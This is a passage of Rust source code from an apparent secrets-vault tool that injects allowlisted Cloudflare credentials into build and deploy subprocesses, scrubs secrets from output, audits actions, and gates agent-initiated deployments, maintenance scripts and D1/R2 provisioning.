                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        // `allowed_keys` restricts which secrets are injected into the child
        // (env allowlist). None = inject every secret in the vault.
        let allowed = |key: &str| match opts.allowed_keys {
            Some(keys) => keys.iter().any(|k| k == key),
            None => true,
        };
        let key = self.require_unlocked_copy()?;
        if self
            .store
            .get_secret_meta(vault_name, &key)?
            .iter()
            .any(|(name, meta)| allowed(name) && meta.expired)
        {
            return Err(VaultError::Policy(
                "An approved subprocess credential has expired".into(),
            ));
        }
        let secret_keys: Vec<String> = secrets.keys().filter(|k| allowed(k)).cloned().collect();
        // Borrow as &str to avoid cloning secret values for the scrubber.
        let secret_values: Vec<&str> = secrets
            .iter()
            .filter(|(k, _)| allowed(k))
            .filter_map(|(_, v)| v.as_str())
            .collect();

        if secret_keys.is_empty() {
            return Err(if vault_exists {
                VaultError::VaultEmpty(vault_name.to_string())
            } else {
                VaultError::VaultNotFound(vault_name.to_string())
            });
        }

        // Audit metadata must never become a plaintext backup of a credential
        // supplied on the command line. Scrub copies of the values before
        // recording anything.
        let scrubbed_args = scrub_output(&args.join(" "), &secret_values);
        let scrubbed_command = scrub_output(command, &secret_values);
        self.audit(
            audit_action,
            &format!(
                "vault={} cmd=\"{} {}\" secrets=[{}]",
                vault_name,
                scrubbed_command,
                scrubbed_args,
                secret_keys.join(",")
            ),
            ctx,
        );

        // Resolve in-vault secret references (${KEY}) so one secret can compose
        // another, mirroring Doppler/Phase reference syntax. Resolution is
        // single-pass, stays inside the same vault, and - critically - only
        // uses APPROVED keys. A disallowed key must never be injected into the
        // child or escape output scrubbing; unknown refs are left verbatim.
        let resolve = |raw: &str| -> String {
            let mut out = raw.to_string();
            for (rk, rv) in &secrets {
                if !allowed(rk) {
                    continue;
                }
                if let Some(rv) = rv.as_str() {
                    out = out.replace(&format!("${{{}}}", rk), rv);
                }
            }
            out
        };
        let env: Vec<(String, String)> = secrets
            .iter()
            .filter(|(k, _)| allowed(k))
            .filter_map(|(k, v)| v.as_str().map(|s| (k.clone(), resolve(s))))
            .collect();

        let result = self
            .spawn(
                command,
                args,
                &env,
                opts.cwd,
                opts.timeout_ms.unwrap_or(DEFAULT_TIMEOUT_MS),
                None,
            )
            .await?;

        // SCRUB secret values from output before returning
        let scrubbed_stdout = scrub_output(&result.stdout, &secret_values);
        let scrubbed_stderr = scrub_output(&result.stderr, &secret_values);
        let was_scrubbed = scrubbed_stdout != result.stdout || scrubbed_stderr != result.stderr;

        if was_scrubbed {
            self.audit(
                "SCRUB",
                &format!("Scrubbed secret values from output of: {}", command),
                ctx,
            );
        }

        Ok(RunResult {
            stdout: scrubbed_stdout,
            stderr: scrubbed_stderr,
            code: result.code,
            secrets_injected: secret_keys,
            scrubbed: was_scrubbed,
        })
    }

    /// Run a raw command string (parses into command + args)
    pub async fn run_command(
        &mut self,
        vault_name: &str,
        command_str: &str,
        opts: &RunOptions<'_>,
        ctx: Option<&CallerContext>,
    ) -> Result<RunResult> {
        let parts =
            shell_words::split(command_str).unwrap_or_else(|_| vec![command_str.to_string()]);
        let (cmd, args) = match parts.split_first() {
            Some((c, rest)) => (c.clone(), rest.to_vec()),
            None => {
                return Err(VaultError::CommandSpawn(
                    String::new(),
                    "Empty command".into(),
                ))
            }
        };
        self.run(vault_name, &cmd, &args, opts, ctx).await
    }

    /// Run a fixed build command with a deliberately empty environment.
    /// Deployment targets use this so project build scripts never receive
    /// Cloudflare credentials.
    async fn run_without_secrets(
        &mut self,
        command_str: &str,
        opts: &RunOptions<'_>,
        ctx: Option<&CallerContext>,
    ) -> Result<RunResult> {
        let parts = shell_words::split(command_str)?;
        let (cmd, args) = parts
            .split_first()
            .ok_or_else(|| VaultError::CommandSpawn(String::new(), "Empty build command".into()))?;
        self.audit("BUILD", &format!("command=\"{}\"", command_str), ctx);
        self.spawn(
            cmd,
            args,
            &[],
            opts.cwd,
            opts.timeout_ms.unwrap_or(DEFAULT_TIMEOUT_MS),
            None,
        )
        .await
    }

    /// Deploy a registered target. The caller supplies only the target
    /// metadata selected by a human; account/project values are never accepted
    /// as per-request agent arguments.
    pub async fn deploy_target(
        &mut self,
        target: &DeploymentTarget,
        ctx: Option<&CallerContext>,
    ) -> Result<DeploymentResult> {
        target.validate().map_err(VaultError::Policy)?;
        Self::verify_target_config_digest(target)?;
        self.op(ctx, Operation::Deploy, &target.vault)?;
        self.validate_agent_target(target, ctx)?;

        let account_id = self.cf_account_id(&target.vault)?;
        if account_id != target.account_id {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}' is bound to a different Cloudflare account",
                target.id
            )));
        }

        let project_dir = PathBuf::from(&target.project_dir);
        let output_dir = project_dir.join(&target.output_dir);
        let build = self
            .run_without_secrets(
                &target.build_command,
                &RunOptions {
                    cwd: Some(&target.project_dir),
                    timeout_ms: Some(1_800_000),
                    allowed_keys: None,
                },
                ctx,
            )
            .await?;
        if build.code != 0 {
            return Err(VaultError::Policy(format!(
                "Build failed for target '{}' with exit code {}:\n{}",
                target.id,
                build.code,
                failure_output_detail(&build.stdout, &build.stderr)
            )));
        }

        // A build may outlive the unlock or change local target metadata.
        self.op(ctx, Operation::Deploy, &target.vault)?;
        self.validate_agent_target(target, ctx)?;
        if self.cf_account_id(&target.vault)? != target.account_id {
            return Err(VaultError::Policy(
                "Deployment account changed during build".into(),
            ));
        }
        Self::verify_target_config_digest(target)?;

        // End-to-end provisioning: declared D1/R2 storage exists before
        // publish, so first deploys succeed without manual setup.
        self.bootstrap_target_storage(target, ctx).await?;

        self.publish_target(target, &output_dir, ctx).await
    }

    fn validate_agent_target(
        &self,
        target: &DeploymentTarget,
        ctx: Option<&CallerContext>,
    ) -> Result<()> {
        if ctx.is_some_and(|caller| caller.caller == crate::policy::Caller::Agent) {
            let targets = self.store.load_deployment_targets()?;
            if !targets.iter().any(|registered| registered == target) {
                return Err(VaultError::Policy(
                    "Deployment target is not registered with this exact metadata".into(),
                ));
            }
            if target.provider == DeploymentProvider::Worker && !target.worker_package_deploy {
                return Err(VaultError::Policy(
                    "Agent deployments require a dynamically adopted Worker target".into(),
                ));
            }
            let workspace = fs::canonicalize(
                std::env::current_dir()
                    .map_err(|e| VaultError::Policy(format!("cannot resolve workspace: {e}")))?,
            )
            .map_err(|e| VaultError::Policy(format!("cannot resolve workspace: {e}")))?;
            let target_dir = fs::canonicalize(&target.project_dir).map_err(|e| {
                VaultError::Policy(format!(
                    "cannot resolve deployment target directory '{}': {e}",
                    target.project_dir
                ))
            })?;
            if !target_dir.starts_with(&workspace) {
                return Err(VaultError::Policy(format!(
                    "Agent deployment target directory must be inside the current workspace: {}. \
Run this command from the repository that owns '{}' (its root or a subdirectory).",
                    target_dir.display(),
                    target.project_dir
                )));
            }
            if target.worker_package_deploy {
                let configs: Vec<_> = ["wrangler.json", "wrangler.jsonc", "wrangler.toml"]
                    .iter()
                    .map(|name| target_dir.join(name))
                    .filter(|path| path.is_file())
                    .collect();
                if configs.len() != 1 {
                    return Err(VaultError::Policy(
                        "Worker target requires exactly one default Wrangler config".into(),
                    ));
                }
                let spec = discover_deployment_spec(&configs[0]).map_err(VaultError::Policy)?;
                if spec.provider != target.provider
                    || spec.project != target.project
                    || spec.project_dir != target_dir
                    || spec.build_command != target.build_command
                    || spec.worker_package_deploy != target.worker_package_deploy
                {
                    return Err(VaultError::Policy(
                        "Worker config no longer matches adopted target".into(),
                    ));
                }
            }
        }
        Ok(())
    }

    async fn publish_target(
        &mut self,
        target: &DeploymentTarget,
        output_dir: &Path,
        ctx: Option<&CallerContext>,
    ) -> Result<DeploymentResult> {
        match target.provider {
            DeploymentProvider::Pages => self.deploy_pages_files(target, output_dir, ctx).await,
            DeploymentProvider::Worker => {
                // Dynamically adopted Workers run the repository's fixed
                // package deploy script. This preserves package predeploy
                // guards (remote migrations and required secret checks) while
                // Vaultly injects only the approved Cloudflare credentials.
                // Legacy human targets retain the old fixed Wrangler path.
                // Inject exactly one authentication method: a scoped token
                // when present, otherwise the email/global-key pair. Never
                // hand both to repository tooling.
                let auth_secrets = self.read_secrets(&target.vault)?;
                let allowed_keys: Vec<String> = if auth_secrets
                    .get("CLOUDFLARE_API_TOKEN")
                    .and_then(Value::as_str)
                    .is_some()
                {
                    vec![
                        "CLOUDFLARE_API_TOKEN".to_string(),
                        "CLOUDFLARE_ACCOUNT_ID".to_string(),
                    ]
                } else {
                    vec![
                        "CLOUDFLARE_EMAIL".to_string(),
                        "CLOUDFLARE_API_KEY".to_string(),
                        "CLOUDFLARE_ACCOUNT_ID".to_string(),
                    ]
                };
                let result = if target.worker_package_deploy {
                    self.run_with_secrets(
                        &target.vault,
                        "npm",
                        &["run".to_string(), "deploy".to_string()],
                        &RunOptions {
                            cwd: Some(&target.project_dir),
                            timeout_ms: Some(1_800_000),
                            allowed_keys: Some(&allowed_keys),
                        },
                        ctx,
                        "DEPLOY_RUN",
                    )
                    .await?
                } else {
                    let args = vec![
                        "wrangler".to_string(),
                        "deploy".to_string(),
                        "--name".to_string(),
                        target.project.clone(),
                    ];
                    self.run_with_secrets(
                        &target.vault,
                        "npx",
                        &args,
                        &RunOptions {
                            cwd: Some(&target.project_dir),
                            timeout_ms: Some(1_800_000),
                            allowed_keys: Some(&allowed_keys),
                        },
                        ctx,
                        "DEPLOY_RUN",
                    )
                    .await?
                };
                if result.code != 0 {
                    return Err(VaultError::CommandFailed(
                        format!("Worker deployment for target '{}'", target.id),
                        result.code,
                        failure_output_detail(&result.stdout, &result.stderr),
                    ));
                }
                self.audit(
                    "DEPLOY",
                    &format!("target={} provider=worker status=success", target.id),
                    ctx,
                );
                Ok(DeploymentResult {
                    target: target.id.clone(),
                    provider: DeploymentProvider::Worker,
                    status: "success".into(),
                    deployment_id: None,
                    url: None,
                    files: 0,
                })
            }
        }
    }

    /// Execute an approved repository maintenance script against a registered
    /// deployment target (e.g. `migrate:apply`, `backup:d1`, `watchdog`).
    ///
    /// Security model (same guarantees as `deploy_target`, plus mutation
    /// gating):
    /// - The agent supplies only `targetId`, script NAME, and an optional
    ///   confirmation word. The command body is resolved from the
    ///   repository's own `package.json` — never from agent input.
    /// - The script name must be in the closed [`APPROVED_TARGET_SCRIPTS`]
    ///   allowlist; anything else is `policy_denied`.
    /// - Gated on `Operation::Run`, which is NOT in the default agent op set:
    ///   agents get `policy_denied` until a human grants `run` via policy
    ///   file. This is the `policy_denied for run` contract.
    /// - Mutating scripts additionally require the typed confirmation word
    ///   AND pass Vaultly's own pending-migration safety verdicts (defense
    ///   in depth alongside the repository's guards): any pending
    ///   destructive-but-unguarded migration, or any failure to verify,
    ///   refuses the execution fail-closed.
    /// - Cleared environment with a fixed credential key set, output
    ///   scrubbing, and audit — via `run_with_secrets`.
    pub async fn exec_target_script(
        &mut self,
        target: &DeploymentTarget,
        script_name: &str,
        confirm: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<TargetExecResult> {
        target.validate().map_err(VaultError::Policy)?;
        Self::verify_target_config_digest(target)?;
        self.op(ctx, Operation::Run, &target.vault)?;
        self.validate_agent_target(target, ctx)?;

        // Fail fast on unknown scripts and missing confirmations BEFORE
        // touching credentials or the network.
        let approved = approved_target_script(script_name).ok_or_else(|| {
            VaultError::Policy(format!(
                "Script '{}' is not an approved target maintenance script for '{}'. Approved: {}",
                script_name,
                target.id,
                APPROVED_TARGET_SCRIPTS
                    .iter()
                    .map(|s| s.name)
                    .collect::<Vec<_>>()
                    .join(", ")
            ))
        })?;
        if approved.mutating {
            if let Some(expected) = approved.confirm_word {
                if confirm != Some(expected) {
                    let msg = format!(
                        "Script '{}' mutates production. Re-run with confirm=\"{}\" to record intent.",
                        script_name, expected
                    );
                    return Err(VaultError::Policy(msg));
                }
            }
        }

        let account_id = self.cf_account_id(&target.vault)?;
        if account_id != target.account_id {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}' is bound to a different Cloudflare account",
                target.id
            )));
        }

        // Repository root is the server working directory (run CLI/MCP from
        // the repository root); the target directory must be inside it.
        let root = fs::canonicalize(
            std::env::current_dir()
                .map_err(|e| VaultError::Policy(format!("cannot resolve repository root: {e}")))?,
        )
        .map_err(|e| VaultError::Policy(format!("cannot resolve repository root: {e}")))?;
        let script_dir = target_script_workdir(&root, Path::new(&target.project_dir), script_name)
            .map_err(VaultError::Policy)?;

        // Defense in depth for mutations: Vaultly independently refuses when
        // it can see pending destructive-but-unguarded migrations, or when it
        // cannot verify migration safety at all (fail closed).
        if approved.mutating {
            let verdicts = self.target_d1_verdicts(target, ctx).await.map_err(|e| {
                VaultError::Policy(format!(
                    "Cannot verify migration safety for '{}': {e}. Refusing.",
                    target.id
                ))
            })?;
            let mut unsafe_files = Vec::new();
            let mut errored = Vec::new();
            for db in &verdicts {
                if let Some(err) = &db.error {
                    errored.push(format!("{}: {}", db.database_name, err));
                }
                for v in &db.verdicts {
                    if !v.safe {
                        unsafe_files.push(v.file.clone());
                    }
                }
            }
            if !unsafe_files.is_empty() || !errored.is_empty() {
                return Err(VaultError::Policy(format!(
                    "Refusing '{}' on '{}': unsafe pending migrations [{}]; unverifiable databases [{}].",
                    script_name,
                    target.id,
                    unsafe_files.join(", "),
                    errored.join("; ")
                )));
            }
        }

        let allowed = target_exec_allowed_keys_for(script_name);
        let script_dir_str = script_dir.to_string_lossy().to_string();
        let result = self
            .run_with_secrets(
                &target.vault,
                "npm",
                &["run".to_string(), script_name.to_string()],
                &RunOptions {
                    cwd: Some(script_dir_str.as_str()),
                    timeout_ms: Some(1_800_000),
                    allowed_keys: Some(&allowed),
                },
                ctx,
                "EXEC_RUN",
            )
            .await?;
        if result.code != 0 {
            return Err(VaultError::CommandFailed(
                format!(
                    "Target maintenance script '{script_name}' for '{}'",
                    target.id
                ),
                result.code,
                failure_output_detail(&result.stdout, &result.stderr),
            ));
        }
        self.audit(
            "EXEC",
            &format!("target={} script={} status=success", target.id, script_name),
            ctx,
        );
        Ok(TargetExecResult {
            target: target.id.clone(),
            script: script_name.to_string(),
            status: "success".into(),
            code: 0,
            injected_keys: result.secrets_injected,
            scrubbed: result.scrubbed,
        })
    }

    /// Read-only preflight for a deployment target: worker existence, worker
    /// secret names, and per-D1-database applied/pending migrations with
    /// safety verdicts. No mutations, no credential values. Gated on the
    /// `Deploy` operation (granted to agents by default) since preflight is
    /// part of the deployment workflow.
    pub async fn preflight_target(
        &mut self,
        target: &DeploymentTarget,
        ctx: Option<&CallerContext>,
    ) -> Result<TargetPreflight> {
        target.validate().map_err(VaultError::Policy)?;
        Self::verify_target_config_digest(target)?;
        self.op(ctx, Operation::Deploy, &target.vault)?;
        self.validate_agent_target(target, ctx)?;

        let account_id = self.cf_account_id(&target.vault)?;
        if account_id != target.account_id {
            return Err(VaultError::Policy(format!(
                "Deployment target '{}' is bound to a different Cloudflare account",
                target.id
            )));
        }

        let (_id, workers) = self.list_workers(&target.vault, ctx).await?;
        let worker_found = workers.iter().any(|w| w == &target.project);
        let worker_secret_names = match self
            .worker_secrets(&target.vault, &target.project, "list", None, None, ctx)
            .await
        {
            Ok(r) => extract_secret_names(&r.data),
            Err(_) => Vec::new(),
        };
        let databases = self
            .target_d1_verdicts(target, ctx)
            .await
            .unwrap_or_default();

        Ok(TargetPreflight {
            target: target.id.clone(),
            account_id,
            worker_found,
            worker_secret_names,
            databases,
        })
    }

    /// Inspect every D1 database bound by the target's Wrangler config:
    /// remote applied migrations vs local files, with safety verdicts.
    /// Per-database failures are captured in `D1Preflight.error`; an
    /// unreadable config fails the whole check (fail closed).
    async fn target_d1_verdicts(
        &mut self,
        target: &DeploymentTarget,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<D1Preflight>> {
        let target_dir = PathBuf::from(&target.project_dir);
        let config_path = Self::target_wrangler_config(&target_dir).ok_or_else(|| {
            VaultError::Policy(format!(
                "No Wrangler config found in target directory '{}'",
                target.project_dir
            ))
        })?;
        let bindings = wrangler_d1_bindings(&config_path).map_err(VaultError::Policy)?;
        let config_dir = config_path
            .parent()
            .map(Path::to_path_buf)
            .unwrap_or_else(|| target_dir.clone());
        let mut out = Vec::new();
        for binding in bindings {
            out.push(
                self.d1_binding_verdict(target, &binding, &config_dir, ctx)
                    .await,
            );
        }
        Ok(out)
    }

    /// First existing default Wrangler config in a target directory.
    fn target_wrangler_config(target_dir: &Path) -> Option<PathBuf> {
        ["wrangler.json", "wrangler.jsonc", "wrangler.toml"]
            .iter()
            .map(|name| target_dir.join(name))
            .find(|path| path.is_file())
    }

    async fn d1_binding_verdict(
        &mut self,
        target: &DeploymentTarget,
        binding: &crate::deploy::D1Binding,
        config_dir: &Path,
        ctx: Option<&CallerContext>,
    ) -> D1Preflight {
        let blank = |error: String| D1Preflight {
            database_name: binding.database_name.clone(),
            database_id: binding.database_id.clone(),
            applied: 0,
            pending: Vec::new(),
            verdicts: Vec::new(),
            error: Some(error),
        };
        // 1. Verify the database exists in the bound account.
        let db_path = format!("/d1/database/{}", urlencode(&binding.database_id));
        match self
            .cloudflare_account_api(&target.vault, "GET", &db_path, None, ctx)
            .await
        {
            Ok(r) if r.status < 400 => {}
            Ok(r) => {
                return blank(format!("database lookup failed: HTTP {}", r.status));
            }
            Err(e) => return blank(format!("database lookup failed: {e}")),
        }
        // 2. Remote applied migrations (missing table = fresh database).
        let query_path = format!("/d1/database/{}/query", urlencode(&binding.database_id));
        let applied = match self
            .cloudflare_account_api(
                &target.vault,
                "POST",
                &query_path,
                Some(serde_json::json!({"sql": "SELECT name FROM d1_migrations"})),
                ctx,
            )
            .await
        {
            Ok(r) => match parse_d1_migration_query(&r.data) {
                Ok(names) => names,
                Err(e) => return blank(format!("migration query failed: {e}")),
            },
            Err(e) => return blank(format!("migration query failed: {e}")),
        };
        // 3. Local migration files.
        let migrations_dir = binding.migrations_dir.as_deref().unwrap_or("migrations");
        let dir = config_dir.join(migrations_dir);
        let mut local_files: Vec<String> = match fs::read_dir(&dir) {
            Ok(entries) => entries
                .filter_map(|e| e.ok())
                .map(|e| e.file_name().to_string_lossy().to_string())
                .filter(|n| is_migration_file(n))
                .collect(),
            Err(e) => {
                return blank(format!(
                    "cannot list local migrations '{}': {e}",
                    dir.display()
                ))
            }
        };
        local_files.sort();
        // 4. Diff + safety verdicts (pending files only).
        let pending = pending_migrations(&local_files, &applied);
        let mut verdicts = Vec::new();
        for file in &pending {
            let sql = match fs::read_to_string(dir.join(file)) {
                Ok(sql) => sql,
                Err(e) => {
                    return blank(format!("cannot read migration '{file}': {e}"));
                }
            };
            verdicts.push(migration_safety_verdict(file, &sql));
        }
        D1Preflight {
            database_name: binding.database_name.clone(),
            database_id: binding.database_id.clone(),
            applied: applied.len(),
            pending,
            verdicts,
            error: None,
        }
    }

    /// Discover and idempotently register a deployment target from a local
    /// Wrangler config. The agent supplies only the selected Vaultly vault and
    /// local config path; account identity comes from the vault and the
    /// Cloudflare resource must already exist in that account.
    /// Default Wrangler config in a project directory: exactly one of
    /// wrangler.json/jsonc/toml. Anything else (zero, several) means a
    /// legacy layout where storage bootstrap stays out of the way.
    fn default_wrangler_config(project_dir: &str) -> Option<PathBuf> {
        let dir = Path::new(project_dir);
        let configs: Vec<PathBuf> = ["wrangler.json", "wrangler.jsonc", "wrangler.toml"]
            .iter()
            .map(|name| dir.join(name))
            .filter(|path| path.is_file())
            .collect();
        if configs.len() == 1 {
            configs.into_iter().next()
        } else {
            None
        }
    }

    /// Reject a Wrangler config that changed after adoption. Legacy targets
    /// without a recorded digest keep their prior behavior.
    fn verify_target_config_digest(target: &DeploymentTarget) -> Result<()> {
        let (Some(path), Some(expected)) = (&target.config_path, &target.config_digest) else {
            return Ok(());
        };
        let path = Path::new(path);
        let bytes = fs::read(path).map_err(|e| {
            VaultError::Policy(format!(
                "recorded Wrangler config '{}' is unreadable: {e}",
                path.display()
            ))
        })?;
        let actual = blake3::hash(&bytes).to_hex().to_string();
        if actual != *expected {
            return Err(VaultError::Policy(format!(
                "Wrangler config '{}' changed since adoption; re-adopt the target",
                path.display()
            )));
        }
        Ok(())
    }

    /// Bucket names from an R2 list response, accepting both the bare-array
    /// shape and the `{"buckets": [...]}` object shape Cloudflare emits.
    fn r2_bucket_names(payload: &Value) -> Vec<String> {
        let items = match payload.get("result") {
            Some(Value::Array(arr)) => arr.clone(),
            Some(obj) => obj
                .get("buckets")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default(),
            None => Vec::new(),
        };
        items
            .iter()
            .filter_map(|b| b.get("name").and_then(Value::as_str))
            .map(|s| s.to_string())
            .collect()
    }

    /// Ensure the D1 databases and R2 buckets declared in the target's own
    /// Wrangler config exist in the target's account, creating the missing
    /// ones so a first deploy succeeds end to end.
    ///
    /// Target-bound provisioning guarantees (same as Pages first-boot):
    /// - Only names declared in the repository's own config, only in the
    ///   vault-bound account. No arbitrary names, no arbitrary accounts.
    /// - `remote: true` R2 references are never created (owned elsewhere).
    /// - New D1 ids are patched back into the same config file so later
    ///   preflight/migrate/deploy keep pointing at the account's database.
    /// - Every creation is audited; API outputs are scrubbed; only names
    ///   (never values) reach results or errors.
    ///
    /// Runs only when the project directory holds exactly one default
    /// Wrangler config; legacy layouts keep prior behavior untouched.
    async fn bootstrap_target_storage(
        &mut self,
        target: &DeploymentTarget,
        ctx: Option<&CallerContext>,
    ) -> Result<()> {
        let _provision_guard = PROVISION_LOCK.lock().await;
        let _cross_process_lock = acquire_provision_lock(&self.store)?;
        let Some(config_path) = Self::default_wrangler_config(&target.project_dir) else {
            return Ok(());
        };

        // ── D1 ──
        let d1 = wrangler_d1_bindings(&config_path).map_err(VaultError::Policy)?;
        if !d1.is_empty() {
            let list = self
                .cloudflare_account_api(&target.vault, "GET", "/d1/database", None, ctx)
                .await?;
            if !(200..300).contains(&list.status) {
                return Err(VaultError::CloudflareResponse(format!(
                    "D1 discovery failed with HTTP {}",
                    list.status
                )));
            }
            let known: Vec<(String, String)> = list
                .data
                .get("result")
                .and_then(Value::as_array)
                .map(|arr| {
                    arr.iter()
                        .filter_map(|db| {
                            let name = db.get("name")?.as_str()?.to_string();
                            let uuid = db.get("uuid")?.as_str()?.to_string();
                            Some((name, uuid))
                        })
                        .collect()
                })
                .unwrap_or_default();
            let mut raw: Option<String> = None;
            for binding in &d1 {
                match known
                    .iter()
                    .find(|(name, _)| name == &binding.database_name)
                {
                    Some((_, uuid)) if uuid == &binding.database_id => {}
                    Some((_, uuid))
                        if binding.database_id.starts_with("00000000-")
                            || binding.database_id.eq_ignore_ascii_case("placeholder") =>
                    {
                        // Explicit provisioning placeholder: adopt the name-matched
                        // database only for a target registered with allowCreate.
                        let _ = uuid;
                        let text =
                            raw.get_or_insert(fs::read_to_string(&config_path).map_err(|e| {
                                VaultError::Policy(format!(
                                    "cannot re-read Wrangler config '{}': {e}",
                                    config_path.display()
                                ))
                            })?);
                        *text = patch_d1_database_id(text, &binding.database_name, uuid)
                            .map_err(VaultError::Policy)?;
                        self.audit(
                            "D1_REUSED",
                            &format!("database={} target={}", binding.database_name, target.id),
                            ctx,
                        );
                    }
                    Some((_, _)) => {
                        return Err(VaultError::Policy(format!(
                            "D1 database '{}' exists with a different UUID than the explicit database_id; refusing to rebind it",
                            binding.database_name
                        )));
                    }
                    None => {
                        let created = self
                            .cloudflare_account_api(
                                &target.vault,
                                "POST",
                                "/d1/database",
                                Some(serde_json::json!({ "name": binding.database_name })),
                                ctx,
                            )
                            .await?;
                        if !(200..300).contains(&created.status) {
                            return Err(VaultError::CloudflareResponse(format!(
                                "D1 creation failed with HTTP {}",
                                created.status
                            )));
                        }
                        let uuid = created
                            .data
                            .get("result")
                            .and_then(|r| r.get("uuid"))
                            .and_then(Value::as_str)
                            .ok_or_else(|| {
                                VaultError::CloudflareResponse(format!(
                                    "D1 '{}' creation returned no database id; create it manually and set database_id",
                                    binding.database_name
                                ))
                            })?;
                        let text =
                            raw.get_or_insert(fs::read_to_string(&config_path).map_err(|e| {
                                VaultError::Policy(format!(
                                    "cannot re-read Wrangler config '{}': {e}",
                                    config_path.display()
                                ))
                            })?);
                        *text = patch_d1_database_id(text, &binding.database_name, uuid)
                            .map_err(VaultError::Policy)?;
                        self.audit(
                            "D1_CREATED",
                            &format!("database={} target={}", binding.database_name, target.id),
                            ctx,
                        );
                    }
                }
            }
            if let Some(text) = raw {
                atomic_write_text(&config_path, &text)?;
            }
        }

        // ── R2 ──
        let r2 = wrangler_r2_bindings(&config_path).map_err(VaultError::Policy)?;
        let mut wanted: Vec<String> = Vec::new();
        for bucket in &r2 {
            if bucket.remote {
                continue;
            }
            for name in [&bucket.bucket_name]
                .into_iter()
                .chain(bucket.preview_bucket_name.as_ref())
            {
                if !wanted.iter().any(|w| w == name) {
                    wanted.push(name.clone());
                }
            }
        }
        if !wanted.is_empty() {
            let list = self
                .cloudflare_account_api(&target.vault, "GET", "/r2/buckets", None, ctx)
                .await?;
            if !(200..300).contains(&list.status) {
                return Err(VaultError::CloudflareResponse(format!(
                    "R2 discovery failed with HTTP {}",
                    list.status
                )));
            }
            let existing = Self::r2_bucket_names(&list.data);
            for name in &wanted {
                if existing.iter().any(|b| b == name) {
                    continue;
                }
                let created = self
                    .cloudflare_account_api(
                        &target.vault,
                        "POST",
                        "/r2/buckets",
                        Some(serde_json::json!({ "name": name })),
                        ctx,
                    )
                    .await?;
                if !(200..300).contains(&created.status) {
                    return Err(VaultError::CloudflareResponse(format!(
                        "R2 bucket creation failed with HTTP {}",
                        created.status
                    )));
                }
                self.audit(
                    "R2_CREATED",
                    &format!("bucket={} target={}", name, target.id),
                    ctx,
                );
            }
        }
        Ok(())
    }

    pub async fn adopt_deployment_target(
        &mut self,
        vault_name: &str,
        config_path: &Path,
        ctx: Option<&CallerContext>,
        allow_create: bool,
    ) -> Result<DeploymentTarget> {
        self.op(ctx, Operation::Deploy, vault_name)?;
        let account_id = self.cf_account_id(vault_name)?;
        let spec = discover_deployment_spec(config_path).map_err(VaultError::Policy)?;

        let resource_exists = match spec.provider {
            DeploymentProvider::Pages => {
                let response = self
                    .cloudflare_account_api(vault_name, "GET", "/pages/projects", None, ctx)
                    .await?;
                if !(200..300).contains(&response.status) {
                    return Err(VaultError::CloudflareResponse(format!(
                        "Pages discovery failed with HTTP {}",
                        response.status
                    )));
                }
                response
                    .data
                    .get("result")
                    .and_then(Value::as_array)
                    .map(|projects| {
                        projects.iter().any(|project| {
                            project.get("name").and_then(Value::as_str) == Some(&spec.project)
                        })
                    })
                    .unwrap_or(false)
            }
            DeploymentProvider::Worker => {
                let (resolved_account, workers) = self.list_workers(vault_name, ctx).await?;
                if resolved_account != account_id {
                    return Err(VaultError::Policy(
                        "Cloudflare account identity changed during target adoption".into(),
                    ));
                }
                workers.iter().any(|worker| worker == &spec.project)
            }
        };
        if !resource_exists && !allow_create {
            return Err(VaultError::Policy(format!(
                "Cloudflare {} '{}' was not found in the selected account",
                match spec.provider {
                    DeploymentProvider::Pages => "Pages project",
                    DeploymentProvider::Worker => "Worker",
                },
                spec.project
            )));
        }
        // End-to-end provisioning: with explicit opt-in, a missing resource
        // is registered anyway and created on first deploy (Workers via the
        // repository's `npm run deploy`; D1/R2 via deploy-time bootstrap of
        // the config's own bindings). Account identity is still verified
        // from the vault above, and only the config-derived project name in
        // that account can ever be created — no arbitrary names.
        let provisioning = !resource_exists;
        let config_bytes = fs::read(config_path).map_err(|e| {
            VaultError::Policy(format!(
                "cannot read Wrangler config '{}': {e}",
                config_path.display()
            ))
        })?;
        let config_digest = blake3::hash(&config_bytes).to_hex().to_string();
        let config_path_str = config_path
            .canonicalize()
            .unwrap_or_else(|_| config_path.to_path_buf())
            .to_string_lossy()
            .to_string();

        let target = DeploymentTarget {
            id: spec.target_id(&account_id),
            provider: spec.provider,
            vault: vault_name.to_string(),
            account_id,
            project: spec.project,
            project_dir: spec.project_dir.to_string_lossy().to_string(),
            build_command: spec.build_command,
            output_dir: spec.output_dir,
            branch: None,
            worker_package_deploy: spec.worker_package_deploy,
            compatibility_date: spec.compatibility_date,
            compatibility_flags: spec.compatibility_flags,
            config_path: Some(config_path_str),
            config_digest: Some(config_digest),
            created_at: chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Millis, true),
        };
        target.validate().map_err(VaultError::Policy)?;

        let store = self.store();
        let mut targets = store.load_deployment_targets()?;
        if let Some(existing) = targets.iter().find(|existing| existing.id == target.id) {
            if !same_target_identity(existing, &target) {
                return Err(VaultError::Policy(format!(
                    "target '{}' already exists with different deployment metadata",
                    target.id
                )));
            }
            self.audit(
                "TARGET_ADOPT",
                &format!("target={} status=already_registered", target.id),
                ctx,
            );
            return Ok(existing.clone());
        }
        targets.push(target.clone());
        store.save_deployment_targets(&targets)?;
        self.audit(
            "TARGET_ADOPT",
            &format!(
                "target={} provider={:?} project={} vault={} provisioning={}",
                target.id, target.provider, target.project, target.vault, provisioning
            ),
            ctx,
        );
        Ok(target)
    }

    async fn deploy_pages_files(
        &mut self,
        target: &DeploymentTarget,
        output_dir: &Path,
        ctx: Option<&CallerContext>,
    ) -> Result<DeploymentResult> {
        if !output_dir.is_dir() {
            return Err(VaultError::Policy(format!(
                "Pages output directory does not exist for target '{}'",
                target.id
            )));
        }
        let files = collect_deploy_files(output_dir)?;
        if files.is_empty() {
            return Err(VaultError::Policy(format!(
                "Pages output directory is empty for target '{}'",
                target.id
            )));
        }
        // Advanced-mode Pages workers (e.g. Nitro's API) live outside the
        // static asset manifest and must be attached to the deployment call.
        let worker_js = collect_pages_worker(output_dir)?;
        if files.len() > 20_000 {
            return Err(VaultError::Policy(
                "Pages deployment exceeds 20,000 files".into(),
            ));
        }

        let secrets = self.read_secrets(&target.vault)?;
        self.reject_expired_keys(
            &target.vault,
            &secrets,
            &[
